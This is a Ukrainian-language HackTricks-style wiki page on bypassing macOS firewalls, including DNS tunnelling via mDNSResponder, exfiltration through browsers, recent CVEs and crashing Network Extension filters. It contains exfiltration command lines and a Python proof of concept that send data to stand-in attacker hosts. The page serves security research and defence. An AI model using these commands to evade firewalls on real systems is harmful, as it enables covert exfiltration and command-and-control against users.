# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Обхід брандмауерів у macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Виявлені методи

Наведені нижче методи працювали в деяких застосунках-брандмауерах для macOS.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Зловживання назвами з білого списку

- Наприклад, назвати шкідливу програму на честь відомих процесів macOS, як-от **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Синтетичне клацання

- Якщо брандмауер запитує в користувача дозвіл, змусьте шкідливу програму **натиснути «Дозволити»**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Використання бінарних файлів, підписаних Apple**

- Наприклад, **`curl`**, а також інші, як-от **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Відомі домени Apple

Брандмауер може дозволяти з’єднання з відомими доменами Apple, як-от **`apple.com`** або **`icloud.com`**. А iCloud можна використовувати як C2.

### <span class="translation-source-anchor" id="generic-bypass"></span>Загальний обхід

Кілька ідей, як спробувати обійти брандмауери

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Перевірка дозволеного трафіку

Знання того, який трафік дозволено, допоможе визначити потенційно внесені до білого списку домени або застосунки, яким дозволено до них звертатися

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Зловживання DNS

У macOS процес **не** звертається безпосередньо до DNS-сервера. Перетворення імен на адреси опосередковується через **XPC** службою **`mDNSResponder`** (`/usr/sbin/mDNSResponder`) — системною службою, підписаною Apple. Тож кожен запит на комп’ютері надсилається назовні як трафік **від `mDNSResponder`** , а не від процесу, якому він потрібен. Тому брандмауери зазвичай беззастережно довіряють цій службі — її блокування порушило б перетворення імен на адреси в усій системі.<sup>[[1]](#references)</sup>

Завдяки цьому DNS залишається відкритим каналом, навіть коли брандмауер блокує власні сокети шкідливої програми:<sup>[[1]](#references)</sup>

1. Шкідлива програма намагається з’єднатися з `evil.com`. Її **власне** вихідне з’єднання перевіряє брандмауер і **блокує**.
2. Натомість шкідлива програма просить `mDNSResponder` **перетворити на адресу** `evil.com` через XPC.
3. Брандмауер перевіряє запит, бачить, що його надіслала довірена служба перетворення імен, підписана Apple, і **дозволяє його**.
4. Запит надходить до DNS-сервера — і якщо зловмисник керує авторитетним сервером для `evil.com`, він контролює обидва кінці обміну.

Оскільки зловмисник контролює цю зону, жодне «з’єднання» не потрібне: дані потайки виводяться всередині **запитаних міток** (наприклад, `<encoded-chunk>.evil.com`), а команди повертаються всередині **записів відповіді** (TXT, A, CNAME…), що є класичним DNS-тунелюванням через процес, для якого повністю дозволено мережевий доступ.

Будь-який непривілейований процес може безпосередньо керувати демоном — це простий спосіб перевірити, чи відкритий цей шлях:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Через браузерні програми

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Через ін’єкцію в процеси

Якщо ви можете **впровадити код у процес** , якому дозволено підключатися до будь-якого сервера, можна обійти захист брандмауера:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Нещодавні вразливості обходу брандмауера macOS (2023–2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Обхід вебфільтра вмісту (Screen Time) — **CVE-2024-44206**
У липні 2024 року Apple виправила критичну помилку в Safari/WebKit, через яку перестав працювати загальносистемний «Вебфільтр вмісту», що використовується батьківським контролем Screen Time.
Спеціально сформований URI (наприклад, із подвійним URL-кодуванням «://») не розпізнається ACL Screen Time, але приймається WebKit, тож запит надсилається без фільтрації. Отже, будь-який процес, здатний відкрити URL-адресу (зокрема в ізольованому середовищі або з непідписаним кодом), може отримати доступ до доменів, які користувач або профіль MDM явно заблокував.<sup>[[2]](#references)</sup>

Практична перевірка (система без виправлення):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Помилка порядку правил Packet Filter (PF) у ранніх версіях macOS 14 «Sonoma»
Під час бета-тестування macOS 14 Apple внесла регресію в оболонку userspace для **`pfctl`**.
Правила з ключовим словом `quick` (яке використовують багато аварійних вимикачів VPN) непомітно ігнорувалися, через що трафік витікав, хоча графічний інтерфейс VPN/брандмауера повідомляв, що його *заблоковано*. Помилку підтвердили кілька постачальників VPN, а в RC 2 (збірка 23A344) її виправили.<sup>[[6]](#references)</sup>

Швидка перевірка витоку:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Зловживання службами-помічниками Apple із цифровим підписом (застарілий спосіб — до macOS 11.2)
До macOS 11.2 список **`ContentFilterExclusionList`** дозволяв приблизно 50 програмам Apple, зокрема **`nsurlsessiond`** і App Store, обходити всі брандмауери з фільтрацією сокетів, реалізовані на базі Network Extension (LuLu, Little Snitch тощо).
Шкідливе програмне забезпечення могло просто запустити виключений процес або впровадити в нього код і тунелювати власний трафік через уже дозволений сокет. Apple повністю видалила список виключень у macOS 11.2, але цей метод і досі актуальний для систем, які неможливо оновити.<sup>[[3]](#references)</sup>

Приклад підтвердження концепції (до 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH для обходу фільтрів доменів Network Extension (macOS 12+)
Постачальники NEFilter Packet/Data орієнтуються на SNI/ALPN у TLS ClientHello. За використання **HTTP/3 через QUIC (UDP/443)** і **зашифрованого Client Hello (ECH)** SNI залишається зашифрованим, NetExt не може проаналізувати потік, а правила для імен хостів часто працюють у режимі fail-open, даючи шкідливому ПЗ змогу звертатися до заблокованих доменів, не торкаючись DNS.<sup>[[5]](#references)</sup>

Мінімальний PoC:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Якщо QUIC/ECH і далі ввімкнено, це простий спосіб обійти фільтр імен хостів.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Нестабільність Network Extension у macOS 15 «Sequoia» (2024–2025)
У ранніх збірках 15.0/15.1 аварійно завершуються сторонні фільтри **Network Extension** (LuLu, Little Snitch, Defender, SentinelOne тощо). Коли фільтр перезапускається, macOS видаляє правила для його потоків, і багато продуктів працюють у режимі fail-open. Якщо засипати фільтр тисячами коротких UDP-потоків (або примусово задіяти QUIC/ECH), це може неодноразово спричиняти аварійне завершення й залишати можливість для C2/викрадання даних, хоча графічний інтерфейс і далі показуватиме, що брандмауер працює.<sup>[[4]](#references)</sup>

Швидке відтворення (безпечне лабораторне середовище):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Поради щодо інструментів для сучасної macOS

1. Перевірка поточних правил PF, які генерують графічні брандмауери:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Перелік бінарних файлів, які вже мають право *вихідного мережевого доступу* (корисно для використання наявного доступу):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Програмно зареєструйте власний фільтр вмісту Network Extension на Objective-C/Swift.  
   Мінімальний PoC без прав root, що пересилає пакети до локального сокета, доступний у вихідному коді **LuLu** Патріка Вордла.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [DEF CON 26 — Патрік Вордл — Вогонь і лід: створення та злам брандмауерів macOS](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Обхід фільтра вебвмісту Apple надає необмежений доступ до заблокованого вмісту (CVE-2024-44206) — Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple вилучила функцію macOS, яка дозволяла програмам обходити захист брандмауера — The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Продукти кібербезпеки виходять з ладу після оновлення macOS Sequoia — SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Використовуйте мережевий захист, щоб запобігти підключенням macOS до небезпечних сайтів — Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Виправлено помилку брандмауера macOS 14 Sonoma! — Блог Mullvad VPN](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
